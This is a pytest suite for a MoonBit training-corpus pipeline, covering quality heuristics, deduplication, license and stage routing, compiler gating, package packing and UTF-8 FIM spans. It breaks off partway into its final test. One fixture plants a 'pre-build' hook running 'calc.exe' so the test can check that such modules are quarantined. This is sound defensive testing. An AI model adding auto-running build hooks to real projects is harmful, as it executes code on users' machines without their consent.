"""Comprehensive Stage 3 CPT corpus pipeline tests (Wave 4-A, GitHub Issue #8).

Covers:
  - Byte-exact `src/mbcorpus/builders/__init__.py` verification (shared across Wave 4).
  - Gate 2 MoonBit file & module heuristics (`heuristics.py`): deprecated files, `#deprecated`
    block stripping, `> 1 KB` snapshot `test` removal, lookup-table literal density, Gzip
    entropy, `moon new` MinHash clone detection, business-line floor, and `abort`/`panic` stubs.
  - Exact SHA-256 + MinHash LSH near-deduplication (`dedup.py`) with `tier1_verified` priority
    and zero-hard-dependency DataTrove export.
  - Stage 3 `CptCorpusBuilder` (`cpt_builder.py`): hard `rl_exclusive_cluster` rejection,
    two-tier compiler & migration gate (both offline mock runner and live `moonc v1.0.0-rc1`),
    Kahn topological subpackage packing, `.mbti` pruning, file/`///|` splitting, single-occurrence
    file invariant, UTF-8 multi-byte `fim_spans` rebasing, Markdown fence `0` legacy `f!(...)`
    enforcement, local `tokenizer.json` counting, 15-cluster `<= 8%` anti-dominance cap, and
    13-column Zstd Parquet round-trip.
"""

from __future__ import annotations

from dataclasses import dataclass
from pathlib import Path
import sys
import types
from typing import Any

import polars as pl
import pyarrow.parquet as pq
import pytest
from tokenizers import Tokenizer
from tokenizers.models import WordLevel
from tokenizers.pre_tokenizers import Whitespace

import mbcorpus.builders as builders_pkg
from mbcorpus.builders.cpt_builder import (
    CPT_PARQUET_ARROW_SCHEMA,
    CptBuilderConfig,
    CptCorpusBuilder,
    CptCorpusRecord,
    assert_single_occurrence_across_records,
    build_markdown_cpt_record,
    classify_and_normalize_module,
    count_cpt_tokens,
    count_legacy_bang_calls,
    enforce_cluster_token_cap,
    estimate_code_tokens,
    load_cpt_builder_config,
    load_local_tokenizer,
    pack_verified_module,
    prune_mbti_content,
    topological_sort_packages,
    validate_cpt_routing_gate,
    validate_fim_spans_utf8,
)
from mbcorpus.io_utils import write_text_lf_nobom
from mbcorpus.mbt_bridge import MbtCoreBridge, find_moon_binaries
from mbcorpus.quality.dedup import (
    DedupConfig,
    DedupItem,
    deduplicate_documents,
    load_dedup_config,
    quality_tier_priority_rank,
    to_datatrove_documents,
)
from mbcorpus.quality.heuristics import (
    HeuristicFilterConfig,
    audit_module_heuristics,
    audit_source_file,
    load_heuristic_filter_config,
    strip_deprecated_blocks,
    truncate_oversized_snapshots,
)
from mbcorpus.quality.split_router import RoutedCandidateRecord
from mbcorpus.toolchain.migrator import SafeSyntaxMigrator
from mbcorpus.toolchain.module_runner import ModuleCheckResult, ModuleWorkspaceRunner


def _has_moon_toolchain() -> bool:
    try:
        find_moon_binaries()
        return True
    except FileNotFoundError:
        return False


HAS_MOON = _has_moon_toolchain()


@pytest.fixture(scope="session")
def live_bridge() -> MbtCoreBridge:
    if not HAS_MOON:
        pytest.skip("MoonBit toolchain (`moon` / `moonrun`) not installed in environment")
    b = MbtCoreBridge()
    b.ensure_built()
    return b


def _make_routed_dict(
    candidate_id: str = "cand_demo",
    *,
    repo_cluster_id: str = "cluster_alpha",
    assigned_cluster: str = "cpt_cluster",
    allowed_stages: list[str] | None = None,
    license_status: str = "permissive",
    spdx_license: str = "Apache-2.0",
    module_or_repo: str = "alice/demo_pkg",
    version_or_sha: str = "0.2.0",
    quality_tier: str = "tier1_verified",
) -> dict[str, Any]:
    return {
        "candidate_id": candidate_id,
        "source_type": "mooncakes",
        "module_or_repo": module_or_repo,
        "version_or_sha": version_or_sha,
        "normalized_repo_url": f"https://github.com/{module_or_repo}",
        "author": module_or_repo.split("/")[0],
        "repo_cluster_id": repo_cluster_id,
        "cluster_member_count": 1,
        "assigned_cluster": assigned_cluster,
        "allowed_stages": ["cpt", "sft"] if allowed_stages is None else allowed_stages,
        "rl_subsplit": "",
        "license_status": license_status,
        "spdx_license": spdx_license,
        "stage_lock": "auto",
        "quality_tier": quality_tier,
        "impl_file_count": 2,
        "test_file_count": 1,
        "test_block_count": 2,
        "routing_reason": "test_fixture",
    }


def _rich_35_line_mbt_source(prefix: str = "vec", extra_salt: int = 1) -> str:
    """Generate >= 35 non-blank, non-comment MoonBit 1.0 business lines with UTF-8 docstrings."""
    lines = [
        "///|",
        f"/// 二维整数向量结构 ({prefix}) — 用于验证 UTF-8 字节偏移计算",
        "#derive(Eq)",
        f"pub(all) struct Vec2_{prefix} {{",
        "  x : Int",
        "  y : Int",
        "}",
        "",
        "///|",
        f"pub(all) suberror MathErr_{prefix} {{",
        "  ZeroNorm",
        "  OutOfRange(Int)",
        "}",
        "",
        "///|",
        f"pub fn make_{prefix}(x : Int, y : Int) -> Vec2_{prefix} {{",
        f"  {{ x: x + {extra_salt - extra_salt}, y }}",
        "}",
        "",
        "///|",
        f"pub fn dot_{prefix}(a : Vec2_{prefix}, b : Vec2_{prefix}) -> Int {{",
        "  let px = a.x * b.x",
        "  let py = a.y * b.y",
        "  px + py",
        "}",
        "",
        "///|",
        f"pub fn manhattan_{prefix}(v : Vec2_{prefix}) -> Int {{",
        "  let ax = if v.x < 0 { -v.x } else { v.x }",
        "  let ay = if v.y < 0 { -v.y } else { v.y }",
        "  ax + ay",
        "}",
        "",
        "///|",
        f"pub fn scale_checked_{prefix}(v : Vec2_{prefix}, factor : Int) -> Vec2_{prefix} raise MathErr_{prefix} {{",
        "  if factor == 0 {",
        "    raise ZeroNorm",
        "  }",
        f"  if factor > {1000 + extra_salt} {{",
        "    raise OutOfRange(factor)",
        "  }",
        "  let nx = v.x * factor",
        "  let ny = v.y * factor",
        "  let mut acc = 0",
        "  for i in 0..<3 {",
        "    acc += i",
        "  }",
        "  ignore(acc)",
        "  { x: nx, y: ny }",
        "}",
    ]
    return "\n".join(lines) + "\n"


# ---------------------------------------------------------------------------
# 1. Shared Package Init & Config Loading
# ---------------------------------------------------------------------------


def test_builders_init_exact_bytes() -> None:
    init_path = Path(builders_pkg.__file__).resolve()
    assert init_path.read_bytes() == b'"""Stage 3-5 dataset builders."""\n'
    assert len(init_path.read_bytes()) == 34


def test_load_configs_from_pipeline_and_sources_yaml() -> None:
    h_cfg = load_heuristic_filter_config()
    assert h_cfg.min_non_template_lines == 30
    assert h_cfg.max_single_line_chars == 1000
    assert h_cfg.max_avg_line_chars == 200.0
    assert h_cfg.max_file_bytes == 102400
    assert h_cfg.min_gzip_ratio == pytest.approx(0.12)
    assert h_cfg.max_snapshot_literal_bytes == 1024
    assert h_cfg.max_stub_fn_ratio == pytest.approx(0.20)
    assert h_cfg.template_jaccard_threshold == pytest.approx(0.80)

    d_cfg = load_dedup_config()
    assert d_cfg.num_perm == 128
    assert d_cfg.jaccard_threshold == pytest.approx(0.85)
    assert d_cfg.shingle_tokens == 5

    b_cfg = load_cpt_builder_config()
    assert b_cfg.max_single_cluster_token_share == pytest.approx(0.08)
    assert b_cfg.moonc_version.startswith("v1.0.0")


# ---------------------------------------------------------------------------
# 2. Gate 2 File & Module Heuristics (`heuristics.py`)
# ---------------------------------------------------------------------------


def test_file_level_heuristics_rejections_and_cleanups() -> None:
    cfg = HeuristicFilterConfig()

    # 1) Deprecated filenames
    assert audit_source_file("deprecated.mbt", "pub fn f() -> Int { 1 }\n", cfg).reason == "deprecated_file"
    assert audit_source_file("pkg/old_deprecated.mbt", "pub fn f() -> Int { 1 }\n", cfg).reason == "deprecated_file"

    # 2) Empty, > 100 KB, > 1000 single-line chars, > 200 avg line chars
    assert audit_source_file("empty.mbt", "   \n\t\n", cfg).reason == "empty_file"
    huge_src = "pub fn x() -> Int { 1 }\n" * 5000
    assert len(huge_src.encode("utf-8")) > cfg.max_file_bytes
    assert audit_source_file("huge.mbt", huge_src, cfg).reason == "exceeds_max_file_bytes"

    long_line = 'pub fn banner() -> String { "' + ("a" * 1050) + '" }\n'
    assert audit_source_file("minified.mbt", long_line, cfg).reason == "exceeds_max_single_line_chars"

    avg_heavy = "\n".join(
        f'let s_{i} : String = "' + ("abcde12345" * 24) + '"'
        for i in range(6)
    ) + "\n"
    assert audit_source_file("wide.mbt", avg_heavy, cfg).reason == "exceeds_max_avg_line_chars"

    # 3) Auto-generated lookup / lexer transition / byte literal tables (> 0.50 with >= 40 tokens)
    dfa_table = (
        "let lexer_transitions : FixedArray[Int] = [\n  "
        + ", ".join(str((-1 if i % 3 == 0 else i * 7)) for i in range(60))
        + "\n]\n"
    )
    dfa_audit = audit_source_file("lexer_table.mbt", dfa_table, cfg)
    assert not dfa_audit.accepted
    assert dfa_audit.reason == "excessive_numeric_or_byte_literals"

    byte_lut = (
        "let crc_bytes : FixedArray[Byte] = [\n  "
        + ", ".join(f"b'\\x{i % 256:02x}'" for i in range(56))
        + "\n]\n"
    )
    assert audit_source_file("crc_lut.mbt", byte_lut, cfg).reason == "excessive_numeric_or_byte_literals"

    # Legitimate math unit tests with `assert_eq(gcd(a, b), c)` must NOT false-positive
    legit_math_tests = (
        'test "gcd_cases" {\n'
        + "".join(f"  assert_eq(gcd({i * 6}, {i * 9}), {i * 3})\n" for i in range(1, 15))
        + "}\n"
    )
    assert audit_source_file("gcd_test.mbt", legit_math_tests, cfg).accepted is True

    # 4) Low-entropy repetitive Gzip ratio (< 0.12 for >= 256 bytes)
    repetitive = "pub fn dup_val(x : Int) -> Int { x + 1 }\n" * 40
    rep_audit = audit_source_file("rep.mbt", repetitive, cfg)
    assert not rep_audit.accepted
    assert rep_audit.reason == "low_gzip_ratio"
    assert rep_audit.gzip_ratio < 0.12


def test_strip_deprecated_blocks_and_truncate_oversized_snapshots() -> None:
    mixed_src = (
        "///|\n"
        "/// Legacy API scheduled for removal\n"
        '#deprecated("Use modern_add instead")\n'
        "pub fn legacy_add(a : Int, b : Int) -> Int {\n"
        "  a + b\n"
        "}\n\n"
        "///|\n"
        "pub fn modern_add(a : Int, b : Int) -> Int {\n"
        "  a + b\n"
        "}\n\n"
        "///|\n"
        'test "small_snapshot_kept" {\n'
        '  inspect(modern_add(2, 3), content="5")\n'
        "}\n\n"
        "///|\n"
        'test "giant_inline_snapshot_dropped" {\n'
        '  inspect(big_dump(), content="' + ("Z" * 1300) + '")\n'
        "}\n\n"
        "///|\n"
        'test "giant_multiline_pipe_snapshot_dropped" {\n'
        "  inspect(\n"
        "    render_ast(),\n"
        "    content=(\n"
        + "".join(f"      #|line_{i:03d}: {{unbalanced_brace_in_snapshot_ok_" + ("x" * 24) + "\n" for i in range(30))
        + "    ),\n"
        "  )\n"
        "}\n"
    )

    no_dep, dep_cnt = strip_deprecated_blocks(mixed_src)
    assert dep_cnt == 1
    assert "legacy_add" not in no_dep
    assert "modern_add" in no_dep

    no_big_snaps, snap_cnt = truncate_oversized_snapshots(no_dep, max_snapshot_literal_bytes=1024)
    assert snap_cnt == 2
    assert "small_snapshot_kept" in no_big_snaps
    assert "giant_inline_snapshot_dropped" not in no_big_snaps
    assert "giant_multiline_pipe_snapshot_dropped" not in no_big_snaps

    full_audit = audit_source_file("api.mbt", mixed_src)
    assert full_audit.accepted is True
    assert full_audit.stripped_deprecated_blocks == 1
    assert full_audit.dropped_oversized_snapshot_tests == 2
    assert "modern_add" in full_audit.cleaned_content
    assert "legacy_add" not in full_audit.cleaned_content


def test_module_level_heuristics_templates_stubs_and_line_floor() -> None:
    cfg = HeuristicFilterConfig()

    # 1) Canonical `moon new` scaffolds (both 1.0 CLI and pre-1.0 fib+hello+@pkg.hello)
    tpl_1_0 = {
        "myapp.mbt": "// Main package file for your library code.\n",
        "cmd/main/main.mbt": '///|\nfn main {\n  println("Hello")\n}\n',
    }
    res_tpl_1 = audit_module_heuristics(tpl_1_0, cfg)
    assert not res_tpl_1.accepted
    assert res_tpl_1.reason == "moon_new_template_clone"

    tpl_fib_hello = {
        "lib.mbt": (
            "pub fn fib(n : Int) -> Int {\n"
            "  match n {\n"
            "    0 => 0\n"
            "    1 => 1\n"
            "    _ => fib(n - 1) + fib(n - 2)\n"
            "  }\n"
            "}\n"
            'pub fn hello() -> String {\n  "Hello, world!"\n}\n'
        ),
        "main/main.mbt": "fn main {\n  println(@custom_user_pkg.hello())\n}\n",
    }
    res_tpl_2 = audit_module_heuristics(tpl_fib_hello, cfg, allow_small_curated=True)
    assert not res_tpl_2.accepted
    assert res_tpl_2.reason == "moon_new_template_clone"
    assert res_tpl_2.max_template_jaccard > 0.80

    # 2) Small clean helper (< 30 lines): rejected by default, accepted when allow_small_curated=True
    small_clean = {
        "clamp.mbt": (
            "pub fn clamp_int(v : Int, lo : Int, hi : Int) -> Int {\n"
            "  if v < lo {\n"
            "    lo\n"
            "  } else if v > hi {\n"
            "    hi\n"
            "  } else {\n"
            "    v\n"
            "  }\n"
            "}\n"
        )
    }
    res_small_strict = audit_module_heuristics(small_clean, cfg, allow_small_curated=False)
    assert not res_small_strict.accepted
    assert res_small_strict.reason == "below_min_non_template_lines"

    res_small_curated = audit_module_heuristics(small_clean, cfg, allow_small_curated=True)
    assert res_small_curated.accepted is True

    # 3) Stub-heavy module (> 20% functions containing abort("todo") / panic())
    stub_heavy = {
        "half_baked.mbt": (
            _rich_35_line_mbt_source("ok")
            + '\npub fn todo_step_one(x : Int) -> Int { abort("todo: implement") }\n'
            + "\npub fn todo_step_two() -> Int { panic() }\n"
        )
    }
    res_stubs = audit_module_heuristics(stub_heavy, cfg)
    assert not res_stubs.accepted
    assert res_stubs.reason == "excessive_abort_stubs"
    assert res_stubs.stub_fn_ratio > 0.20

    # Legitimate guard `if idx < 0 { abort("index out of bounds") }` inside real module passes!
    valid_with_guard = {
        "vec.mbt": (
            _rich_35_line_mbt_source("safe")
            + "\npub fn checked_at(xs : Array[Int], idx : Int) -> Int {\n"
            + '  if idx < 0 || idx >= xs.length() { abort("index out of bounds") }\n'
            + "  xs[idx]\n"
            + "}\n"
        )
    }
    assert audit_module_heuristics(valid_with_guard, cfg).accepted is True


# ---------------------------------------------------------------------------
# 3. Exact SHA-256 + MinHash LSH Near-Dedup & DataTrove Bridge (`dedup.py`)
# ---------------------------------------------------------------------------


def test_exact_and_minhash_near_dedup_priority_winner_and_datatrove(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    base_doc = "\n".join(
        f"pub fn compute_stage_{i}(x : Int, y : Int) -> Int {{ (x * {i + 3}) + (y - {i}) }}"
        for i in range(30)
    ) + "\n"
    near_dup_doc = base_doc + "// minor trailing comment tweak\n"
    distinct_doc = "\n".join(
        f"pub enum AstNode_{i} {{ Leaf(String); Branch(Array[Int]) }}"
        for i in range(30)
    ) + "\n"

    items = [
        DedupItem(
            doc_id="doc_exact_tier2",
            text="\ufeff" + base_doc.replace("\n", "\r\n"),
            priority_rank=quality_tier_priority_rank("tier2_migrated"),
        ),
        DedupItem(
            doc_id="doc_exact_tier1",
            text=base_doc,
            priority_rank=quality_tier_priority_rank("tier1_verified"),
        ),
        DedupItem(
            doc_id="doc_near_tier2",
            text=near_dup_doc,
            priority_rank=quality_tier_priority_rank("tier2_migrated"),
        ),
        DedupItem(
            doc_id="doc_distinct_tier1",
            text=distinct_doc,
            priority_rank=quality_tier_priority_rank("tier1_verified"),
        ),
    ]

    summary = deduplicate_documents(items, DedupConfig(num_perm=128, jaccard_threshold=0.85, shingle_tokens=5))
    assert summary.kept_ids == ("doc_exact_tier1", "doc_distinct_tier1")
    assert summary.exact_dropped_ids == ("doc_exact_tier2",)
    assert summary.near_dropped_ids == ("doc_near_tier2",)

    # Verify optional `to_datatrove_documents` behavior without hard dependency
    monkeypatch.setitem(sys.modules, "datatrove", None)
    monkeypatch.setitem(sys.modules, "datatrove.data", None)
    with pytest.raises(ImportError, match="datatrove"):
        to_datatrove_documents(summary.kept)

    # Verify conversion when `datatrove.data.Document` is available
    @dataclass
    class FakeDataTroveDoc:
        text: str
        id: str
        metadata: dict[str, Any]

    fake_pkg = types.ModuleType("datatrove")
    fake_data_mod = types.ModuleType("datatrove.data")
    fake_data_mod.Document = FakeDataTroveDoc  # type: ignore[attr-defined]
    monkeypatch.setitem(sys.modules, "datatrove", fake_pkg)
    monkeypatch.setitem(sys.modules, "datatrove.data", fake_data_mod)

    dt_docs = to_datatrove_documents(summary.kept)
    assert len(dt_docs) == 2
    assert dt_docs[0].id == "doc_exact_tier1"
    assert dt_docs[0].text == base_doc


# ---------------------------------------------------------------------------
# 4. Strict Cluster Isolation, Offline Two-Tier Gate, Topological Sort & FIM
# ---------------------------------------------------------------------------


def test_strict_cluster_isolation_rejects_rl_exclusive_and_bad_licenses() -> None:
    builder = CptCorpusBuilder()
    files = {"moon.mod": 'name = "alice/rl_leak"\nversion = "0.1.0"\n', "lib.mbt": _rich_35_line_mbt_source()}

    rl_routed = RoutedCandidateRecord(
        candidate_id="rl_cand_1",
        source_type="mooncakes",
        module_or_repo="alice/rl_leak",
        version_or_sha="0.1.0",
        normalized_repo_url="https://github.com/alice/rl_leak",
        author="alice",
        repo_cluster_id="cluster_rl_secret",
        cluster_member_count=1,
        assigned_cluster="rl_exclusive_cluster",
        allowed_stages=("rl",),
        rl_subsplit="rl_train",
        license_status="permissive",
        spdx_license="MIT",
        stage_lock="auto",
        quality_tier="tier1_verified",
        impl_file_count=1,
        test_file_count=1,
        test_block_count=3,
        routing_reason="stratified_rl",
    )

    with pytest.raises(ValueError, match="rl_exclusive_cluster"):
        validate_cpt_routing_gate(rl_routed)

    with pytest.raises(ValueError, match="rl_exclusive_cluster"):
        builder.build_preverified_module(files, rl_routed)

    with pytest.raises(ValueError, match="allowed_stages"):
        validate_cpt_routing_gate(_make_routed_dict(allowed_stages=["sft"]))

    with pytest.raises(ValueError, match="license_status"):
        validate_cpt_routing_gate(_make_routed_dict(license_status="rejected_spdx"))

    cfg_perm, _ = validate_cpt_routing_gate(_make_routed_dict(license_status="permissive"))
    assert cfg_perm == "cpt_permissive"

    cfg_docs, _ = validate_cpt_routing_gate(
        _make_routed_dict(license_status="share_alike", spdx_license="CC-BY-SA-4.0", allowed_stages=["cpt"])
    )
    assert cfg_docs == "cpt_docs_cc_by_sa"


def test_offline_two_tier_compiler_gate_with_mock_runner(tmp_path: Path) -> None:
    class FakeCompilerRunner:
        def __init__(self, *, pass_deny_warn: bool = True, pass_relaxed: bool = True) -> None:
            self.pass_deny_warn = pass_deny_warn
            self.pass_relaxed = pass_relaxed
            self.calls: list[bool] = []

        def check_module(self, module_dir: Path, *, deny_warn: bool = True, frozen: bool = True) -> ModuleCheckResult:
            self.calls.append(deny_warn)
            ok = self.pass_deny_warn if deny_warn else self.pass_relaxed
            return ModuleCheckResult(module_dir=module_dir, quarantined=False, passed=ok, returncode=(0 if ok else 1))

    # Case 1: Pre-build hook is quarantined statically BEFORE `check_module` is ever called!
    evil_dir = tmp_path / "evil_mod"
    evil_dir.mkdir()
    write_text_lf_nobom(evil_dir / "moon.mod", 'name = "evil/hook"\nversion = "0.1.0"\n')
    write_text_lf_nobom(evil_dir / "moon.pkg.json", '{"pre-build": [{"command": "calc.exe"}]}\n')
    write_text_lf_nobom(evil_dir / "lib.mbt", _rich_35_line_mbt_source("evil"))
    spy_runner = FakeCompilerRunner()
    evil_res = classify_and_normalize_module(evil_dir, runner=spy_runner)
    assert not evil_res.accepted
    assert evil_res.rejection_reason == "quarantined_build_script"
    assert spy_runner.calls == []

    # Case 2: Legacy `moon.mod.json` + `assert_eq!` upgrades cleanly into `tier2_migrated`
    leg_dir = tmp_path / "legacy_mod"
    leg_dir.mkdir()
    write_text_lf_nobom(
        leg_dir / "moon.mod.json",
        '{"name": "bob/legacy_demo", "version": "0.1.2", "license": "MIT"}\n',
    )
    write_text_lf_nobom(leg_dir / "moon.pkg.json", '{"import": ["moonbitlang/core/strconv"]}\n')
    write_text_lf_nobom(leg_dir / "lib.mbt", _rich_35_line_mbt_source("leg"))
    write_text_lf_nobom(
        leg_dir / "lib_test.mbt",
        'test "legacy_macro" {\n  assert_eq!(make_leg(1, 2).x, 1)\n  inspect!(make_leg(3, 4).y, content="4")\n}\n',
    )
    t2_res = classify_and_normalize_module(leg_dir, runner=FakeCompilerRunner())
    assert t2_res.accepted is True
    assert t2_res.quality_tier == "tier2_migrated"
    assert t2_res.upgraded_moon_mod_json is True
    assert "moon.mod" in t2_res.normalized_files
    assert "moon.mod.json" not in t2_res.normalized_files
    assert "moon.pkg.json" not in t2_res.normalized_files
    assert count_legacy_bang_calls(t2_res.normalized_files["lib_test.mbt"]) == 0

    # Case 3: Unmigratable `f!(...)` user error call is strictly REJECTED!
    bad_bang_dir = tmp_path / "bad_bang_mod"
    bad_bang_dir.mkdir()
    write_text_lf_nobom(bad_bang_dir / "moon.mod", 'name = "bob/bad_bang"\nversion = "0.1.0"\n')
    write_text_lf_nobom(
        bad_bang_dir / "lib.mbt",
        _rich_35_line_mbt_source("bang") + '\npub fn old_err(s : String) -> Int { parse_int!(s) }\n',
    )
    bad_res = classify_and_normalize_module(bad_bang_dir, runner=FakeCompilerRunner())
    assert not bad_res.accepted
    assert "residual_legacy_bang_call" in bad_res.rejection_reason


def test_offline_mode_when_moon_binaries_missing(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Simulate a Linux CI container without `moon` / `moonrun` installed."""
    import mbcorpus.builders.cpt_builder as cpt_mod

    def _raise_no_moon() -> tuple[Path, Path]:
        raise FileNotFoundError("moon not installed")

    monkeypatch.setattr(cpt_mod, "find_moon_binaries", _raise_no_moon)

    class OfflineRunner:
        def check_module(self, module_dir: Path, *, deny_warn: bool = True, frozen: bool = True) -> ModuleCheckResult:
            return ModuleCheckResult(module_dir=module_dir, quarantined=False, passed=True, returncode=0)

    mod_dir = tmp_path / "offline_ci_mod"
    mod_dir.mkdir()
    write_text_lf_nobom(mod_dir / "moon.mod.json", '{"name": "ci/offline_pkg", "version": "0.1.0"}\n')
    write_text_lf_nobom(mod_dir / "lib.mbt", _rich_35_line_mbt_source("ci"))
    write_text_lf_nobom(mod_dir / "lib_test.mbt", 'test "ci" {\n  assert_eq!(make_ci(1, 2).x, 1)\n}\n')

    builder = CptCorpusBuilder(runner=OfflineRunner(), bridge=None)
    recs, cls_res, aud = builder.build_module_from_dir(
        mod_dir,
        _make_routed_dict(candidate_id="ci_cand", module_or_repo="ci/offline_pkg"),
    )
    assert cls_res.accepted is True
    assert cls_res.quality_tier == "tier2_migrated"
    assert aud is not None and aud.accepted is True
    assert len(recs) == 1
    validate_fim_spans_utf8(recs[0].text, recs[0].fim_spans)


def test_kahn_topological_sort_mbti_pruning_and_utf8_fim_spans() -> None:
    # Verify Kahn's topological sort + cycle fallback
    dag_imports = {
        "cmd/main": ["acme/compiler/eval", "acme/compiler/parser"],
        "eval": ["acme/compiler/parser", "acme/compiler/ast"],
        "parser": ["acme/compiler/ast", "moonbitlang/core/string"],
        "ast": [],
    }
    assert topological_sort_packages("acme/compiler", dag_imports) == [
        "ast",
        "parser",
        "eval",
        "cmd/main",
    ]

    cyclic_imports = {
        "pkg_b": ["acme/cyc/pkg_a"],
        "pkg_a": ["acme/cyc/pkg_b"],
        "leaf": [],
    }
    cyc_order = topological_sort_packages("acme/cyc", cyclic_imports)
    assert cyc_order[0] == "leaf"
    assert set(cyc_order) == {"leaf", "pkg_a", "pkg_b"}

    # Verify `.mbti` empty-section stripping & empty `.mbti` omission
    raw_mbti = (
        "// Generated using `moon info`, DON'T EDIT IT\n"
        'package "acme/compiler/ast"\n\n'
        "// Values\n"
        "pub fn make_ast(x : Int) -> Int\n\n"
        "// Errors\n\n"
        "// Types and methods\n\n"
        "// Type aliases\n\n"
        "// Traits\n"
    )
    pruned = prune_mbti_content(raw_mbti)
    assert "// Values" in pruned
    assert "// Errors" not in pruned
    assert "// Traits" not in pruned
    assert "DON'T EDIT IT" not in pruned

    all_empty_mbti = (
        "// Generated using `moon info`, DON'T EDIT IT\n"
        'package "acme/compiler/cmd/main"\n\n'
        "// Values\n\n// Errors\n\n// Types and methods\n\n// Type aliases\n\n// Traits\n"
    )
    assert prune_mbti_content(all_empty_mbti) == ""

    # Verify full `module_pack` ordering + UTF-8 multi-byte FIM span rebasing
    mod_files = {
        "moon.mod": 'name = "acme/compiler"\nversion = "0.3.0"\nlicense = "Apache-2.0"\n',
        "ast/moon.pkg": "",
        "ast/pkg.generated.mbti": raw_mbti,
        "ast/ast.mbt": _rich_35_line_mbt_source("ast"),
        "ast/ast_test.mbt": '///|\ntest "中文测试名称 🚀" {\n  assert_eq(make_ast(2, 3).x, 2)\n}\n',
        "cmd/main/moon.pkg": 'import {\n  "acme/compiler/ast",\n}\n\npkgtype(kind: "executable")\n',
        "cmd/main/pkg.generated.mbti": all_empty_mbti,
        "cmd/main/main.mbt": "///|\nfn main {\n  let v = @ast.make_ast(5, 6)\n  println(v.x)\n}\n",
    }
    recs, audit, rej = pack_verified_module(
        routed=_make_routed_dict(candidate_id="acme_compiler", module_or_repo="acme/compiler"),
        files=mod_files,
        quality_tier="tier1_verified",
    )
    assert rej == ""
    assert audit is not None and audit.accepted
    assert len(recs) == 1
    pack = recs[0]
    assert pack.doc_type == "module_pack"

    # Check exact header ordering: moon.mod -> ast (moon.pkg -> mbti -> impl -> test) -> cmd/main
    pos_mod = pack.text.index("// === File: moon.mod ===")
    pos_ast_pkg = pack.text.index("// === File: ast/moon.pkg ===")
    pos_ast_mbti = pack.text.index("// === File: ast/pkg.generated.mbti ===")
    pos_ast_impl = pack.text.index("// === File: ast/ast.mbt ===")
    pos_ast_test = pack.text.index("// === File: ast/ast_test.mbt ===")
    pos_main_pkg = pack.text.index("// === File: cmd/main/moon.pkg ===")
    pos_main_impl = pack.text.index("// === File: cmd/main/main.mbt ===")
    assert pos_mod < pos_ast_pkg < pos_ast_mbti < pos_ast_impl < pos_ast_test < pos_main_pkg < pos_main_impl
    assert "cmd/main/pkg.generated.mbti" not in pack.text

    # Every UTF-8 FIM byte span must slice cleanly despite Chinese/emoji characters
    assert len(pack.fim_spans) >= 5
    validate_fim_spans_utf8(pack.text, pack.fim_spans)
    raw_bytes = pack.text.encode("utf-8")
    fn_bodies = [
        raw_bytes[sp["start_byte"] : sp["end_byte"]].decode("utf-8")
        for sp in pack.fim_spans
        if sp["kind"] == "fn_body"
    ]
    assert any("px + py" in body for body in fn_bodies)


def test_oversized_pack_splitting_and_single_occurrence_invariant() -> None:
    small_pack_cfg = CptBuilderConfig(max_pack_bytes=1200, max_pack_tokens=320)
    files = {
        "moon.mod": 'name = "acme/split_demo"\nversion = "0.1.0"\n',
        "moon.pkg": "",
        "alpha.mbt": _rich_35_line_mbt_source("alpha", extra_salt=3),
        "beta.mbt": _rich_35_line_mbt_source("beta", extra_salt=7),
    }
    recs, _audit, rej = pack_verified_module(
        routed=_make_routed_dict(candidate_id="split_demo", module_or_repo="acme/split_demo"),
        files=files,
        quality_tier="tier1_verified",
        config=small_pack_cfg,
    )
    assert rej == ""
    assert len(recs) >= 2

    # Every split pack has valid UTF-8 FIM spans and `0` legacy bang calls, and every file
    #/block-slice appears AT MOST ONCE across all packs (never duplicated or emitted standalone).
    for r in recs:
        validate_fim_spans_utf8(r.text, r.fim_spans)
        assert count_legacy_bang_calls(r.text) == 0

    assert_single_occurrence_across_records(recs)

    # Deliberately duplicating a record/unit must trip `assert_single_occurrence_across_records`
    with pytest.raises(AssertionError, match="Duplicate file unit"):
        assert_single_occurrence_across_records([recs[0], recs[0]])


def test_markdown_docs_and_literate_mbt_md_fence_validation() -> None:
    good_lit = (
        "# Vector Guide\n\n"
        "Modern MoonBit 1.0 uses `suberror` and `assert_eq` without `!`:\n\n"
        "```moonbit\n"
        "pub fn double(x : Int) -> Int {\n"
        "  x * 2\n"
        "}\n\n"
        "test {\n"
        "  assert_eq(double(21), 42)\n"
        "}\n"
        "```\n"
    )
    cfg_name, lit_rec, err = build_markdown_cpt_record(
        routed=_make_routed_dict(candidate_id="guide_1"),
        rel_path="README.mbt.md",
        markdown_text=good_lit,
    )
    assert err == ""
    assert cfg_name == "cpt_permissive"
    assert lit_rec is not None
    assert lit_rec.doc_type == "literate_mbt_md"
    assert lit_rec.fim_spans == ()

    # Legacy `assert_eq!(...)` inside a checked MoonBit code fence MUST be rejected
    bad_doc = (
        "# Outdated Tutorial\n\n"
        "This snippet still uses pre-1.0 bang syntax:\n\n"
        "```moonbit\n"
        "test {\n"
        "  assert_eq!(1 + 1, 2)\n"
        "}\n"
        "```\n"
    )
    _, rejected_rec, rej_reason = build_markdown_cpt_record(
        routed=_make_routed_dict(
            candidate_id="docs_bad",
            license_status="share_alike",
            spdx_license="CC-BY-SA-4.0",
            allowed_stages=["cpt"],
        ),
        rel_path="next/language/old.md",
        markdown_text=bad_doc,
    )
    assert rejected_rec is None
    assert "legacy_bang_call_in_fence" in rej_reason

    # Intentional `moonbit nocheck` fence is allowed in CC-BY-SA docs
    nocheck_doc = (
        "# Migration Notes\n\n"
        "Deprecated syntax shown in a `nocheck` fence:\n\n"
        "```moonbit nocheck\n"
        "assert_eq!(1, 1)\n"
        "```\n\n"
        "Modern 1.0 replacement:\n\n"
        "```moonbit\n"
        "test {\n  assert_eq(1, 1)\n}\n"
        "```\n"
    )
    doc_cfg_name, doc_rec, doc_err = build_markdown_cpt_record(
        routed=_make_routed_dict(
            candidate_id="docs_ok",
            license_status="share_alike",
            spdx_license="CC-BY-SA-4.0",
            allowed_stages=["cpt"],
        ),
        rel_path="next/language/migration.md",
        markdown_text=nocheck_doc,
    )
    assert doc_err == ""
    assert doc_cfg_name == "cpt_docs_cc_by_sa"
    assert doc_rec is not None
    assert doc_rec.doc_type == "doc_markdown"
    assert doc_rec.fim_spans == ()


# ---------------------------------------------------------------------------
# 5. Local Tokenizer Counting, 15-Cluster <= 8% Cap & Parquet Schema
# ---------------------------------------------------------------------------


def test_local_tokenizer_and_15_cluster_anti_dominance_cap_and_parquet(tmp_path: Path) -> None:
    # Build a 100% offline local `tokenizer.json` to test `load_local_tokenizer`
